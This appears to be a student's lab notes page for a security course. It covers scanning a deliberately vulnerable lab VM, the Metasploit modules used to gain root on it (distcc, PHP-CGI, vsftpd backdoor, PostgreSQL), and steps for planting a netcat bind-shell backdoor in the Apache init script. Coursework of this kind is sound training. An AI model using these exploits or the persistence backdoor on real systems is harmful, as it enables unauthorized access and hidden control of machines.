[Next: John the Ripper](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-9-1:-John-the-Ripper-Class-Activity)

[Back: Shellshock Exploit](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-7-1:-Shellshock-Exploit-Class-Activity)

[back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)

***

[Vulnerability Assessment](https://docs.google.com/document/d/1IxVzHUF8zGD6rnSDkwT7b93A-XFJjUS8hqWALb3WrtA/edit)

**Resources**
* Target 3
* * sec335admin/sec335test
* Configure Kali and Target3 on Host only
Tools to setup
* nmap
* nessus
* openvas
* metasploit

Get Target 3 VM
* v:\Fall2019\Sec335  
User:sec335admin
pass:sec335test
* host only

***

NMAP to scan open ports

* nmap -p- [target3 ip]

***

OpenVAS scan
* test for vulnerable ports found with nmap

***

Nessus Scan
* test for vulnerable ports found with nmap


***

**Metasploit**
* Find as many ways to access server (obtain Root Level access)

                              **

Ingreslock
* telnet [IP of target] 1524(port)

DistCC Detection and Remote Code Execution
* use unix/misc/distcc_exec

PostgreSQL - Weak Password
* use exploit/linux/postgre/postgre_payload

NVT: PHP-CGI
* use multi/http/php_cgi_arg_injection

NVT: vsftpd
* use unix/ftp/vsftpd_234_backdoor

***

**Installing a Backdoor**
* add netcat commands to Apache start script
* * /etc/init.d/apache2
* * add command after ENV path
* * Use the -l -p and -e switches for nc to start a listener with a /bin/bash shell on port 1060
* * run apache2 script
* * * nc [target ip] 1060
* * show that a backdoor is running

***

[Next: John the Ripper](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-9-1:-John-the-Ripper-Class-Activity)

[Back: Shellshock Exploit](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-7-1:-Shellshock-Exploit-Class-Activity)

[back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)